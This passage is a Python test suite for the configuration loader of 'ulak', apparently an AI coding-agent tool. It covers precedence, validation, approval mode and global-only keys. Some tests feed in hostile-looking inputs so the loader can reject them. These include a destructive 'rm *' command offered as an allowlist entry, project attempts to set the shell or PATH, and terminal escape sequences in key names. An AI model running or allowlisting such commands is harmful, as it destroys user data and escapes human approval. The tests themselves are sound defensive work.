from __future__ import annotations

import contextlib
import dataclasses
import hashlib
import json
import os
import tomllib
import unittest
from collections.abc import Callable, Iterator, Mapping
from pathlib import Path
from types import SimpleNamespace
from typing import Any

from tests.support.tempdir import TemporaryDirectory
from ulak.core.config import (
    GLOBAL_ONLY_KEYS,
    USER_LAYER_KEYS,
    CheckConfig,
    Config,
    format_toml_value,
    global_config_dir,
    load_config,
)
from ulak.core.types import ConfigError

REPO_ROOT = Path(__file__).resolve().parents[1]

PROJECT = "project:ulak.toml"


def write(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(text.encode("utf-8"))


def project_file_hash(root: Path) -> str:
    return hashlib.sha256((root / "ulak.toml").read_bytes()).hexdigest()


def read_approvals(global_dir: Path) -> list[SimpleNamespace]:
    """The approvals in trusted.json, sorted by root; [] without the file."""
    path = global_dir / "trusted.json"
    if not path.exists():
        return []
    entries = json.loads(path.read_text(encoding="utf-8"))["approvals"].values()
    return sorted((SimpleNamespace(**entry) for entry in entries), key=lambda a: a.root)


class Workspace:
    """A temporary repository root and global configuration directory."""

    def __init__(self, base: Path) -> None:
        self.base = base
        self.root = base / "repo"
        self.root.mkdir()
        self.global_dir = base / "global"
        self.global_dir.mkdir()

    @property
    def global_origin(self) -> str:
        return f"global:{self.global_dir / 'config.toml'}"

    def project(self, text: str) -> None:
        write(self.root / "ulak.toml", text)

    def global_file(self, text: str) -> None:
        write(self.global_dir / "config.toml", text)

    def load(
        self,
        *,
        env: Mapping[str, str] | None = None,
        cli: Mapping[str, Any] | None = None,
        confirm: Callable[[str], bool | None] | None = None,
        root: Path | None | bool = True,
    ) -> Config:
        chosen = self.root if root is True else (None if root is False else root)
        assert chosen is None or isinstance(chosen, Path)
        return load_config(
            chosen,
            global_dir=self.global_dir,
            env=env or {},
            cli=cli or {},
            confirm=confirm,
        )


@contextlib.contextmanager
def workspace() -> Iterator[Workspace]:
    with TemporaryDirectory() as tmp:
        yield Workspace(Path(tmp).resolve())


class DefaultsTests(unittest.TestCase):
    def test_defaults(self) -> None:
        with workspace() as ws:
            cfg = ws.load()
        self.assertEqual(cfg.core.default_mode, "edit")
        self.assertEqual(cfg.core.instructions_file, "AGENTS.md")
        self.assertEqual(cfg.core.ignore_file, ".ulakignore")
        self.assertEqual(cfg.core.protected_paths, (".git", ".ulak", "ulak.toml", ".ulakignore"))
        self.assertEqual(cfg.context.max_file_chars, 60000)
        self.assertEqual(cfg.context.max_files, 20000)
        self.assertEqual(cfg.context.find_max_results, 200)
        self.assertEqual(cfg.context.exclude, ())
        self.assertIs(cfg.context.include_git_status, True)
        self.assertEqual(cfg.files.fallback_encoding, "")
        self.assertEqual(cfg.files.newline, "auto")
        self.assertIs(cfg.apply.confirm_delete, True)
        self.assertEqual(cfg.apply.confirm_rewrite_over, 500)
        self.assertEqual(
            cfg.commands.allow,
            ("git status", "git status --short", "git diff --stat", "git log --oneline -n *"),
        )
        self.assertEqual(cfg.commands.always_confirm, ())
        self.assertEqual(cfg.commands.approval, "ask")
        self.assertEqual(cfg.commands.shell, "auto")
        self.assertEqual(cfg.commands.timeout, 300)
        self.assertEqual(cfg.commands.output_max_chars, 12000)
        self.assertEqual(cfg.commands.output_filter, "")
        self.assertEqual(dict(cfg.commands.env), {})
        self.assertEqual(cfg.commands.env_passthrough, ())
        self.assertIs(cfg.checks_options.run_all, False)
        self.assertIs(cfg.checks_options.show_passing_output, False)
        self.assertEqual(cfg.checks, ())
        self.assertEqual(cfg.auto.max_iterations, 500)
        self.assertEqual(cfg.auto.max_turns, 1000)
        self.assertIs(cfg.redact.enabled, True)
        self.assertEqual(cfg.redact.mode, "placeholder")
        self.assertEqual(cfg.redact.disable, ())
        self.assertEqual(cfg.redact.allow_paths, ())
        self.assertIs(cfg.redact.entropy, False)
        self.assertEqual(cfg.redact.extra_secret_files, ())
        self.assertIs(cfg.project_trusted, True)
        self.assertEqual(cfg.warnings, ())
        self.assertTrue(all(origin == "default" for origin in cfg.origins.values()))
        self.assertEqual(cfg.origins["core.default_mode"], "default")

    def test_backend_tables_kept_raw(self) -> None:
        with workspace() as ws:
            cfg = ws.load()
            self.assertEqual(cfg.backends.get("clipboard", {}), {})
            ws.project(
                "[backends.clipboard]\nmax_message_chars = 5000\n[backends.myplug]\nx = 1.5\n"
            )
            cfg = ws.load()
        self.assertEqual(dict(cfg.backends["clipboard"]), {"max_message_chars": 5000})
        self.assertEqual(dict(cfg.backends["myplug"]), {"x": 1.5})
        self.assertEqual(cfg.origins["backends.clipboard.max_message_chars"], PROJECT)

    def test_backend_tables_merged_key_by_key(self) -> None:
        with workspace() as ws:
            ws.global_file('[backends.openai]\nbase_url = "https://gw.example.invalid/v1"\n')
            ws.project('[backends.openai]\nmodel = "m1"\n')
            cfg = ws.load(cli={"backends.openai.temperature": 0.5})
        self.assertEqual(
            dict(cfg.backends["openai"]),
            {"base_url": "https://gw.example.invalid/v1", "model": "m1", "temperature": 0.5},
        )
        self.assertEqual(cfg.origins["backends.openai.base_url"], ws.global_origin)
        self.assertEqual(cfg.origins["backends.openai.model"], PROJECT)
        self.assertEqual(cfg.origins["backends.openai.temperature"], "cli")

    def test_backend_value_must_be_table(self) -> None:
        with workspace() as ws:
            ws.project("[backends]\nclipboard = 3\n")
            with self.assertRaises(ConfigError) as caught:
                ws.load()
        self.assertIn("backends.clipboard", str(caught.exception))
        self.assertIn(PROJECT, str(caught.exception))

    def test_dataclass_fields_cover_every_key(self) -> None:
        with workspace() as ws:
            cfg = ws.load()
        dotted = set()
        for section in (
            "core",
            "context",
            "files",
            "apply",
            "commands",
            "auto",
            "redact",
            "memory",
        ):
            for field in dataclasses.fields(getattr(cfg, section)):
                dotted.add(f"{section}.{field.name}")
        for field in dataclasses.fields(cfg.checks_options):
            dotted.add(f"check_options.{field.name}")
        dotted.add("checks")
        self.assertEqual(dotted, set(cfg.origins))

    def test_config_is_frozen(self) -> None:
        with workspace() as ws:
            cfg = ws.load()
        with self.assertRaises(dataclasses.FrozenInstanceError):
            cfg.core.default_mode = "ask"  # type: ignore[misc]
        with self.assertRaises(TypeError):
            cfg.backends["x"] = {}  # type: ignore[index]


class PrecedenceTests(unittest.TestCase):
    def test_project_overrides_global(self) -> None:
        with workspace() as ws:
            ws.global_file('[core]\ninstructions_file = "openai"\ndefault_mode = "ask"\n')
            ws.project('[core]\ninstructions_file = "fake"\n')
            cfg = ws.load()
        self.assertEqual(cfg.core.instructions_file, "fake")
        self.assertEqual(cfg.core.default_mode, "ask")
        self.assertEqual(cfg.origins["core.instructions_file"], PROJECT)
        self.assertEqual(cfg.origins["core.default_mode"], ws.global_origin)

    def test_env_overrides_project(self) -> None:
        with workspace() as ws:
            ws.project('[core]\ninstructions_file = "openai"\n')
            cfg = ws.load(env={"ULAK_CORE_INSTRUCTIONS_FILE": "fake"})
        self.assertEqual(cfg.core.instructions_file, "fake")
        self.assertEqual(cfg.origins["core.instructions_file"], "env:ULAK_CORE_INSTRUCTIONS_FILE")

    def test_cli_overrides_env(self) -> None:
        with workspace() as ws:
            cfg = ws.load(
                env={"ULAK_CORE_INSTRUCTIONS_FILE": "fake"},
                cli={"core.instructions_file": "openai"},
            )
        self.assertEqual(cfg.core.instructions_file, "openai")
        self.assertEqual(cfg.origins["core.instructions_file"], "cli")

    def test_lists_replaced_not_appended(self) -> None:
        with workspace() as ws:
            ws.global_file('[context]\nexclude = ["a/*", "b/*"]\n')
            ws.project('[context]\nexclude = ["c/*"]\n')
            cfg = ws.load(confirm=lambda prompt: True)
        # Dropping a global exclude needs an approval.
        self.assertEqual(cfg.context.exclude, ("c/*",))

    def test_no_root_uses_global_and_env_only(self) -> None:
        with workspace() as ws:
            ws.project('[core]\ninstructions_file = "fake"\n')
            ws.global_file("[auto]\nmax_iterations = 7\n")
            cfg = ws.load(root=False, env={"ULAK_AUTO_MAX_TURNS": "3"})
        self.assertEqual(cfg.core.instructions_file, "AGENTS.md")
        self.assertEqual(cfg.auto.max_iterations, 7)
        self.assertEqual(cfg.auto.max_turns, 3)

    def test_no_global_dir(self) -> None:
        with workspace() as ws:
            ws.project('[core]\ninstructions_file = "fake"\n')
            cfg = load_config(ws.root, global_dir=None, env={}, cli={}, confirm=None)
        self.assertEqual(cfg.core.instructions_file, "fake")

    def test_origins_reported(self) -> None:
        with workspace() as ws:
            ws.global_file("[context]\nmax_files = 10\n")
            ws.project("[context]\nfind_max_results = 2\n")
            cfg = ws.load(
                env={"ULAK_APPLY_CONFIRM_DELETE": "true"},
                cli={"commands.timeout": 30},
            )
        self.assertEqual(cfg.origins["context.max_files"], ws.global_origin)
        self.assertEqual(cfg.origins["context.find_max_results"], PROJECT)
        self.assertEqual(cfg.origins["apply.confirm_delete"], "env:ULAK_APPLY_CONFIRM_DELETE")
        self.assertEqual(cfg.origins["commands.timeout"], "cli")
        self.assertEqual(cfg.origins["core.instructions_file"], "default")
        self.assertEqual(cfg.origins["checks"], "default")
        self.assertTrue(ws.global_origin.startswith("global:"))
        with self.assertRaises(TypeError):
            cfg.origins["core.instructions_file"] = "x"  # type: ignore[index]


class EnvironmentTests(unittest.TestCase):
    def test_env_values_parsed_to_key_type(self) -> None:
        with workspace() as ws:
            cfg = ws.load(
                env={
                    "ULAK_COMMANDS_TIMEOUT": "45",
                    "ULAK_APPLY_CONFIRM_DELETE": "false",
                    "ULAK_REDACT_ENTROPY": "1",
                    "ULAK_CONTEXT_INCLUDE_GIT_STATUS": "No",
                    "ULAK_FILES_FALLBACK_ENCODING": "cp1254",
                    "ULAK_CORE_INSTRUCTIONS_FILE": "NOTES.md",
                }
            )
        self.assertEqual(cfg.commands.timeout, 45)
        self.assertIs(cfg.apply.confirm_delete, False)
        self.assertIs(cfg.redact.entropy, True)
        self.assertIs(cfg.context.include_git_status, False)
        self.assertEqual(cfg.files.fallback_encoding, "cp1254")
        self.assertEqual(cfg.core.instructions_file, "NOTES.md")
        self.assertEqual(cfg.origins["core.instructions_file"], "env:ULAK_CORE_INSTRUCTIONS_FILE")

    def test_env_wrong_type_is_error(self) -> None:
        with workspace() as ws:
            for name, value in (
                ("ULAK_COMMANDS_TIMEOUT", "soon"),
                ("ULAK_APPLY_CONFIRM_DELETE", "maybe"),
                ("ULAK_AUTO_MAX_TURNS", ""),
            ):
                with self.subTest(name=name), self.assertRaises(ConfigError) as caught:
                    ws.load(env={name: value})
                message = str(caught.exception)
                self.assertIn(f"env:{name}", message)
                self.assertNotIn(value or "\x00", message)

    def test_env_non_scalar_key_is_error(self) -> None:
        with workspace() as ws, self.assertRaises(ConfigError) as caught:
            ws.load(env={"ULAK_COMMANDS_ALLOW": "rm *"})
        self.assertIn("commands.allow", str(caught.exception))
        self.assertIn("env:ULAK_COMMANDS_ALLOW", str(caught.exception))

    def test_env_unknown_key_in_known_section_is_error(self) -> None:
        with workspace() as ws, self.assertRaises(ConfigError) as caught:
            ws.load(env={"ULAK_CORE_BACKND": "fake"})
        self.assertEqual(str(caught.exception), "unknown key core.backnd in env:ULAK_CORE_BACKND")

    def test_other_ulak_variables_ignored(self) -> None:
        secret = "sk-" + "x1" * 12
        with workspace() as ws:
            cfg = ws.load(
                env={
                    "ULAK_CONFIG_DIR": str(ws.base),
                    "ULAK_COLOR": "1",
                    "ULAK_OPENAI_API_KEY": secret,
                    "PATH": "/bin",
                    "ulak_core_instructions_file": "fake",
                }
            )
        self.assertEqual(cfg.core.instructions_file, "AGENTS.md")


class ValidationTests(unittest.TestCase):
    def test_unknown_key_is_error(self) -> None:
        with workspace() as ws:
            ws.project("[context]\nmax_filez = 3\n")
            with self.assertRaises(ConfigError) as caught:
                ws.load()
        self.assertEqual(
            str(caught.exception), "unknown key context.max_filez in project:ulak.toml"
        )

    def test_unknown_section_is_error(self) -> None:
        with workspace() as ws:
            ws.global_file("[contxt]\nmax_files = 3\n")
            with self.assertRaises(ConfigError) as caught:
                ws.load()
        self.assertEqual(str(caught.exception), f"unknown key contxt in {ws.global_origin}")

    def test_unknown_key_names_are_escaped_in_errors(self) -> None:
        bad = "x\x1b[2K\r\u202e"
        quoted = json.dumps(bad)
        cases = [
            (f"[core]\n{quoted} = 1\n", 'unknown key core."x\\u001b[2K\\r\\u202e" in '),
            (f"[{quoted}]\nk = 1\n", 'unknown key "x\\u001b[2K\\r\\u202e" in '),
            (
                f'[[checks]]\nname = "t"\ncmd = "c"\n{quoted} = 1\n',
                'unknown key checks[1]."x\\u001b[2K\\r\\u202e" in ',
            ),
            (
                f"[backends]\n{quoted} = 1\n",
                'wrong type for key backends."x\\u001b[2K\\r\\u202e" in ',
            ),
        ]
        for text, expected in cases:
            with self.subTest(text=text), workspace() as ws:
                ws.project(text)
                with self.assertRaises(ConfigError) as caught:
                    ws.load()
                message = str(caught.exception)
                self.assertTrue(message.startswith(expected), message)
                self.assertTrue(message.isprintable(), message)
        with workspace() as ws, self.assertRaises(ConfigError) as caught:
            ws.load(env={"ULAK_CORE_" + bad: "1"})
        message = str(caught.exception)
        self.assertTrue(message.isprintable(), message)
        self.assertIn('unknown key core."x\\u001b[2k\\r\\u202e" in ', message)
        self.assertIn("env:ULAK_CORE_x\\u001b[2K\\u000d\\u202e", message)

    def test_regex_errors_are_escaped(self) -> None:
        # re.error quotes characters of the pattern in some messages, for
        # example "bad character range z-<ESC>".
        pattern = json.dumps("[z-\x1b]")
        cases = [
            (f"[commands]\noutput_filter = {pattern}\n", "commands.output_filter"),
            (
                f'[[checks]]\nname = "t"\ncmd = "c"\nfilter = {pattern}\n',
                "checks[1].filter",
            ),
        ]
        for text, dotted in cases:
            with self.subTest(dotted=dotted), workspace() as ws:
                ws.project(text)
                with self.assertRaises(ConfigError) as caught:
                    ws.load()
                message = str(caught.exception)
                self.assertTrue(message.isprintable(), message)
                self.assertIn(f"invalid value for key {dotted} in project:ulak.toml", message)
                self.assertIn("not a regular expression (", message)
                self.assertIn("z-\\u001b", message)

    def test_unknown_cli_key_is_error(self) -> None:
        with workspace() as ws, self.assertRaises(ConfigError) as caught:
            ws.load(cli={"core.nope": 1})
        self.assertEqual(str(caught.exception), "unknown key core.nope in cli")

    def test_wrong_type_is_error(self) -> None:
        with workspace() as ws:
            ws.project('[commands]\ntimeout = "soon"\n')
            with self.assertRaises(ConfigError) as caught:
                ws.load()
        message = str(caught.exception)
        self.assertIn("commands.timeout", message)
        self.assertIn(PROJECT, message)
        self.assertIn("integer", message)

    def test_wrong_types_of_every_kind(self) -> None:
        cases = [
            "[core]\ninstructions_file = 3\n",
            '[core]\nprotected_paths = ".git"\n',
            "[core]\nprotected_paths = [1]\n",
            "[apply]\nconfirm_delete = 1\n",
            "[commands]\ntimeout = true\n",
            "[commands]\ntimeout = 1.5\n",
            "[context]\nmax_files = -1\n",
            "[commands]\ntimeout = 0\n",
            '[core]\ndefault_mode = "chat"\n',
            '[files]\nnewline = "cr"\n',
            '[redact]\nmode = "mask"\n',
            '[files]\nfallback_encoding = "no-such-codec"\n',
            '[files]\nfallback_encoding = "base64"\n',
            '[files]\nfallback_encoding = "rot13"\n',
            '[files]\nfallback_encoding = "zlib"\n',
            '[commands]\noutput_filter = "("\n',
            "core = 3\n",
            '[check_options]\nrun_all = "yes"\n',
            "[checks]\nrun_all = true\n",
            '[commands]\napproval = "always"\n',
            "[commands]\napproval = true\n",
            "checks = 3\n",
            "checks = [3]\n",
            "backends = 3\n",
        ]
        with workspace() as ws:
            for text in cases:
                ws.global_file(text)
                with self.subTest(text=text), self.assertRaises(ConfigError) as caught:
                    ws.load()
                self.assertIn(ws.global_origin, str(caught.exception))

    def test_commands_env_must_map_strings(self) -> None:
        with workspace() as ws:
            ws.global_file("[commands]\nenv = { A = 1 }\n")
            with self.assertRaises(ConfigError) as caught:
                ws.load()
            self.assertIn("commands.env", str(caught.exception))
            ws.global_file('[commands]\nenv = { LANG = "C" }\n')
            cfg = ws.load()
        self.assertEqual(dict(cfg.commands.env), {"LANG": "C"})

    def test_syntax_error_names_origin(self) -> None:
        with workspace() as ws:
            ws.project("[core\n")
            with self.assertRaises(ConfigError) as caught:
                ws.load()
        self.assertIn(PROJECT, str(caught.exception))

    def test_bom_and_crlf_accepted(self) -> None:
        with workspace() as ws:
            (ws.root / "ulak.toml").write_bytes(
                b'\xef\xbb\xbf[core]\r\ninstructions_file = "fake"\r\ndefault_mode = "ask"\r\n'
            )
            cfg = ws.load()
        self.assertEqual(cfg.core.instructions_file, "fake")
        self.assertEqual(cfg.core.default_mode, "ask")

    def test_non_utf8_file_is_error(self) -> None:
        with workspace() as ws:
            (ws.root / "ulak.toml").write_bytes(b'[core]\ninstructions_file = "\xfe"\n')
            with self.assertRaises(ConfigError) as caught:
                ws.load()
        self.assertIn(PROJECT, str(caught.exception))

    def test_wildcard_only_allow_entry_is_config_error(self) -> None:
        with workspace() as ws:
            for entry in ("*", " *", "\t* x", "**"):
                ws.global_file(f"[commands]\nallow = [{json.dumps(entry)}]\n")
                with self.subTest(entry=entry), self.assertRaises(ConfigError) as caught:
                    ws.load()
                self.assertIn("commands.allow", str(caught.exception))
                self.assertIn(ws.global_origin, str(caught.exception))
                self.assertIn("before the first '*'", str(caught.exception))
            # Only '*' is a wildcard: '?' and '[' are literal
            # text, so these entries match only commands that start with it.
            accepted = (
                "python -m pytest*",
                "make test",
                "p?thon -m pytest*",
                "?",
                "[ab]",
                "?*",
                "??*",
                " ?*",
                "[a-z]*",
                "[!\x00]*",
            )
            ws.global_file(f"[commands]\nallow = {json.dumps(list(accepted))}\n")
            cfg = ws.load()
        self.assertEqual(cfg.commands.allow, accepted)

    def test_wildcard_only_allow_entry_in_project_is_error_even_untrusted(self) -> None:
        with workspace() as ws:
            ws.project('[commands]\nallow = ["*"]\n')
            with self.assertRaises(ConfigError):
                ws.load()

    def test_cli_wrong_type_is_error(self) -> None:
        with workspace() as ws, self.assertRaises(ConfigError) as caught:
            ws.load(cli={"commands.timeout": "30"})
        self.assertIn("commands.timeout", str(caught.exception))
        self.assertIn("cli", str(caught.exception))


class ChecksTests(unittest.TestCase):
    def test_checks_list_parsed(self) -> None:
        with workspace() as ws:
            ws.global_file(
                '[[checks]]\nname = "tests"\ncmd = "python -m pytest -q"\ntimeout = 300\n\n'
                '[[checks]]\nname = "lint"\ncmd = "ruff check ."\nfilter = "error"\n'
            )
            cfg = ws.load()
        self.assertEqual(
            cfg.checks,
            (
                CheckConfig(
                    name="tests",
                    cmd="python -m pytest -q",
                    timeout=300,
                    filter="",
                    origin=ws.global_origin,
                ),
                CheckConfig(
                    name="lint",
                    cmd="ruff check .",
                    timeout=None,
                    filter="error",
                    origin=ws.global_origin,
                ),
            ),
        )
        self.assertEqual(cfg.origins["checks"], ws.global_origin)

    def test_check_options_parsed(self) -> None:
        # Decision 0026: the options live in [check_options], so one file
        # holds them and the [[checks]] entries.
        with workspace() as ws:
            ws.global_file(
                "[check_options]\nrun_all = true\nshow_passing_output = true\n\n"
                '[[checks]]\nname = "t"\ncmd = "make test"\n'
            )
            cfg = ws.load()
            self.assertIs(cfg.checks_options.run_all, True)
            self.assertIs(cfg.checks_options.show_passing_output, True)
            self.assertEqual(cfg.origins["check_options.run_all"], ws.global_origin)
            self.assertEqual([check.name for check in cfg.checks], ["t"])
            cfg = ws.load(
                env={"ULAK_CHECK_OPTIONS_RUN_ALL": "false"},
                cli={"check_options.show_passing_output": False},
            )
        self.assertIs(cfg.checks_options.run_all, False)
        self.assertEqual(cfg.origins["check_options.run_all"], "env:ULAK_CHECK_OPTIONS_RUN_ALL")
        self.assertIs(cfg.checks_options.show_passing_output, False)
        self.assertEqual(cfg.origins["check_options.show_passing_output"], "cli")

    def test_check_options_in_project_file(self) -> None:
        with workspace() as ws:
            ws.project("[check_options]\nrun_all = true\n")
            cfg = ws.load()
        self.assertIs(cfg.checks_options.run_all, True)
        self.assertIs(cfg.project_trusted, True)

    def test_old_checks_table_rejected(self) -> None:
        with workspace() as ws:
            ws.global_file("[checks]\nrun_all = true\n")
            with self.assertRaises(ConfigError) as caught:
                ws.load()
        message = str(caught.exception)
        self.assertIn(ws.global_origin, message)
        self.assertIn("[check_options]", message)
        self.assertIn("[[checks]]", message)

    def test_old_checks_environment_variable_rejected(self) -> None:
        for name in ("ULAK_CHECKS_RUN_ALL", "ULAK_CHECKS_SHOW_PASSING_OUTPUT"):
            with self.subTest(name=name), workspace() as ws:
                with self.assertRaises(ConfigError) as caught:
                    ws.load(env={name: "true"})
                message = str(caught.exception)
                self.assertIn(f"env:{name}", message)
                self.assertIn(name.replace("CHECKS", "CHECK_OPTIONS"), message)
        with workspace() as ws, self.assertRaises(ConfigError) as caught:
            ws.load(cli={"checks.run_all": True})
        self.assertIn("unknown key checks.run_all in cli", str(caught.exception))

    def test_check_entry_errors(self) -> None:
        cases = {
            '[[checks]]\nname = "t"\n': "checks[1].cmd",
            '[[checks]]\ncmd = "x"\n': "checks[1].name",
            '[[checks]]\nname = "t"\ncmd = "x"\nshell = "y"\n': "checks[1].shell",
            '[[checks]]\nname = "t"\ncmd = "x"\ntimeout = "1"\n': "checks[1].timeout",
            '[[checks]]\nname = "t"\ncmd = ""\n': "checks[1].cmd",
            '[[checks]]\nname = "t"\ncmd = "x"\n[[checks]]\nname = "t"\ncmd = "y"\n': "checks[2].name",
        }
        with workspace() as ws:
            for text, key in cases.items():
                ws.global_file(text)
                with self.subTest(key=key), self.assertRaises(ConfigError) as caught:
                    ws.load()
                self.assertIn(key, str(caught.exception))
                self.assertIn(ws.global_origin, str(caught.exception))

    def test_project_checks_replace_global_checks(self) -> None:
        with workspace() as ws:
            ws.global_file('[[checks]]\nname = "g"\ncmd = "make g"\n')
            ws.project('[[checks]]\nname = "p"\ncmd = "make p"\n')
            cfg = ws.load(confirm=lambda text: True)
        self.assertEqual([check.name for check in cfg.checks], ["p"])
        self.assertEqual(cfg.checks[0].origin, PROJECT)


class GlobalDirTests(unittest.TestCase):
    def test_global_dir_windows_uses_local_appdata(self) -> None:
        local = "C:\\Users\\someone\\AppData\\Local"
        path = global_config_dir({"LOCALAPPDATA": local, "APPDATA": "C:\\x"}, "win32")
        self.assertEqual(path, Path(local) / "ulak")

    def test_ulak_home_wins_when_it_is_absolute(self) -> None:
        env = {"ULAK_HOME": "/srv/ulak", "ULAK_CONFIG_DIR": "/srv/old"}
        self.assertEqual(global_config_dir(env, "darwin"), Path("/srv/ulak"))
        env["ULAK_HOME"] = "relative"
        self.assertEqual(global_config_dir(env, "darwin"), Path("/srv/old"))

    def test_global_dir_env_override(self) -> None:
        for platform in ("win32", "linux", "darwin"):
            with self.subTest(platform=platform):
                path = global_config_dir(
                    {"ULAK_CONFIG_DIR": "/srv/ulakcfg", "APPDATA": "/a", "XDG_CONFIG_HOME": "/x"},
                    platform,
                )
                self.assertEqual(path, Path("/srv/ulakcfg"))

    def test_global_dir_xdg(self) -> None:
        self.assertEqual(
            global_config_dir({"XDG_CONFIG_HOME": "/x/cfg", "HOME": "/h"}, "linux"),
            Path("/x/cfg") / "ulak",
        )
        # A relative XDG_CONFIG_HOME is invalid by the XDG specification.
        self.assertEqual(
            global_config_dir({"XDG_CONFIG_HOME": "rel", "HOME": "/h"}, "darwin"),
            Path("/h") / ".config" / "ulak",
        )

    def test_global_dir_posix_home(self) -> None:
        self.assertEqual(
            global_config_dir({"HOME": "/h"}, "darwin"), Path("/h") / ".config" / "ulak"
        )

    def test_global_dir_windows_without_local_appdata_uses_userprofile(self) -> None:
        profile = "C:\\Users\\someone"
        self.assertEqual(
            global_config_dir({"USERPROFILE": profile}, "win32"),
            Path(profile) / "AppData" / "Local" / "ulak",
        )

    def test_empty_override_ignored(self) -> None:
        self.assertEqual(
            global_config_dir({"ULAK_CONFIG_DIR": "", "HOME": "/h"}, "linux"),
            Path("/h") / ".config" / "ulak",
        )


class GlobalOnlyTests(unittest.TestCase):
    def test_global_only_keys_listed(self) -> None:
        self.assertEqual(
            GLOBAL_ONLY_KEYS,
            frozenset(
                {
                    "commands.shell",
                    "commands.env",
                    "commands.approval",
                    "memory.enabled",
                }
            ),
        )
        # Global-only keys that the environment and the command line, the
        # user's own layers, may set as well.
        self.assertEqual(USER_LAYER_KEYS, frozenset({"commands.approval", "memory.enabled"}))
        self.assertLessEqual(USER_LAYER_KEYS, GLOBAL_ONLY_KEYS)

    def _assert_rejected(self, text: str, dotted: str) -> None:
        with workspace() as ws:
            ws.project(text)
            with self.assertRaises(ConfigError) as caught:
                ws.load(confirm=lambda prompt: True)
        self.assertTrue(
            str(caught.exception).startswith(
                f"key {dotted} is not accepted from project:ulak.toml"
            ),
            str(caught.exception),
        )

    def test_project_file_cannot_set_global_only_keys(self) -> None:
        for dotted in sorted(GLOBAL_ONLY_KEYS):
            section, _, key = dotted.rpartition(".")
            with self.subTest(key=dotted):
                self._assert_rejected(f'[{section}]\n{key} = ""\n', dotted)

    def test_project_file_cannot_set_shell(self) -> None:
        self._assert_rejected('[commands]\nshell = "bash -c"\n', "commands.shell")

    def test_project_file_cannot_set_env(self) -> None:
        self._assert_rejected('[commands]\nenv = { PATH = "/tmp" }\n', "commands.env")

    def test_global_file_may_set_global_only_keys(self) -> None:
        with workspace() as ws:
            ws.global_file(
                '[commands]\nshell = "bash -c"\nenv = { A = "b" }\n'
                '[backends.openai]\nbase_url = "https://gw.example.invalid/v1"\n'
            )
            cfg = ws.load()
        self.assertEqual(cfg.commands.shell, "bash -c")
        self.assertEqual(cfg.origins["commands.shell"], ws.global_origin)
        self.assertEqual(dict(cfg.commands.env), {"A": "b"})
        self.assertEqual(cfg.backends["openai"]["base_url"], "https://gw.example.invalid/v1")

    def test_env_cannot_set_global_only_keys(self) -> None:
        # Accepted from the global file only.
        for name, dotted in (
            ("ULAK_COMMANDS_SHELL", "commands.shell"),
            ("ULAK_COMMANDS_ENV", "commands.env"),
        ):
            with self.subTest(name=name), workspace() as ws:
                with self.assertRaises(ConfigError) as caught:
                    ws.load(env={name: "x"})
                self.assertEqual(
                    str(caught.exception), f"key {dotted} is not accepted from env:{name}"
                )

    def test_cli_cannot_set_global_only_keys(self) -> None:
        for dotted in sorted(GLOBAL_ONLY_KEYS - USER_LAYER_KEYS):
            with self.subTest(key=dotted), workspace() as ws:
                with self.assertRaises(ConfigError) as caught:
                    ws.load(cli={dotted: ""})
                self.assertEqual(str(caught.exception), f"key {dotted} is not accepted from cli")

    def test_keys_of_earlier_versions_are_passed_over(self) -> None:
        old = (
            '[core]\nbackend = "clipboard"\nplugins = ["x"]\ndefault_mode = "ask"\n'
            '[context]\nmap_depth = 2\npinned = ["a.md"]\n[apply]\npreview = "ask"\nstrict = true\n'
            "[auto]\nstop_when_checks_pass = true\n[session]\nkeep = 3\n[update]\nx = 1\n"
            '[backends.openai]\nbase_url = "https://gw.example.invalid/v1"\n'
        )
        with workspace() as ws:
            ws.global_file(old)
            ws.project(old)
            cfg = ws.load(env={"ULAK_CORE_BACKEND": "clipboard", "ULAK_SESSION_KEEP": "3"})
        self.assertEqual(cfg.core.default_mode, "ask")
        self.assertEqual(cfg.warnings, ())
        self.assertFalse([k for k in cfg.origins if k.startswith(("session", "update"))])

    def test_other_backend_keys_accepted_from_project(self) -> None:
        with workspace() as ws:
            ws.project(
                '[backends.openai]\nmodel = "m"\n[backends.clipboard]\nmax_message_chars = 9\n'
            )
            cfg = ws.load()
        self.assertEqual(cfg.backends["openai"]["model"], "m")
        self.assertEqual(cfg.backends["clipboard"]["max_message_chars"], 9)
        self.assertIs(cfg.project_trusted, True)


class ApprovalModeTests(unittest.TestCase):
    """`[commands] approval`: ask by default, auto on request."""

    def test_approval_default_is_ask(self) -> None:
        with workspace() as ws:
            cfg = ws.load()
        self.assertEqual(cfg.commands.approval, "ask")
        self.assertEqual(cfg.origins["commands.approval"], "default")

    def test_approval_auto_from_global_file_environment_and_cli(self) -> None:
        with workspace() as ws:
            ws.global_file('[commands]\napproval = "auto"\n')
            cfg = ws.load()
            self.assertEqual(cfg.commands.approval, "auto")
            self.assertEqual(cfg.origins["commands.approval"], ws.global_origin)
            cfg = ws.load(env={"ULAK_COMMANDS_APPROVAL": "ask"})
            self.assertEqual(cfg.commands.approval, "ask")
            self.assertEqual(cfg.origins["commands.approval"], "env:ULAK_COMMANDS_APPROVAL")
            (ws.global_dir / "config.toml").unlink()
            cfg = ws.load(env={"ULAK_COMMANDS_APPROVAL": "auto"})
            self.assertEqual(cfg.commands.approval, "auto")
            cfg = ws.load(cli={"commands.approval": "auto"})
        self.assertEqual(cfg.commands.approval, "auto")
        self.assertEqual(cfg.origins["commands.approval"], "cli")

    def test_project_file_cannot_set_approval(self) -> None:
        for value in ("auto", "ask"):
            with self.subTest(value=value), workspace() as ws:
                ws.project(f'[commands]\napproval = "{value}"\n')
                with self.assertRaises(ConfigError) as caught:
                    ws.load(confirm=lambda prompt: True)
                # The message also says where the key belongs.
                self.assertEqual(
                    str(caught.exception),
                    "key commands.approval is not accepted from project:ulak.toml; it is "
                    "global only: set it in the global config.toml or with the environment "
                    "variable ULAK_COMMANDS_APPROVAL",
                )

    def test_approval_values_checked(self) -> None:
        with workspace() as ws:
            for source in (
                {"env": {"ULAK_COMMANDS_APPROVAL": "yes"}},
                {"cli": {"commands.approval": "all"}},
            ):
                with self.subTest(source=source), self.assertRaises(ConfigError) as caught:
                    ws.load(**source)
                self.assertIn("commands.approval", str(caught.exception))
                self.assertIn("ask, auto", str(caught.exception))


# (dotted key, project file text, value in the Config, the safe value)
SAFETY_CASES: tuple[tuple[str, str, Callable[[Config], Any], Any], ...] = (
    ("redact.enabled", "[redact]\nenabled = false\n", lambda c: c.redact.enabled, True),
    ("redact.mode", '[redact]\nmode = "block"\n', lambda c: c.redact.mode, "placeholder"),
    (
        "redact.disable",
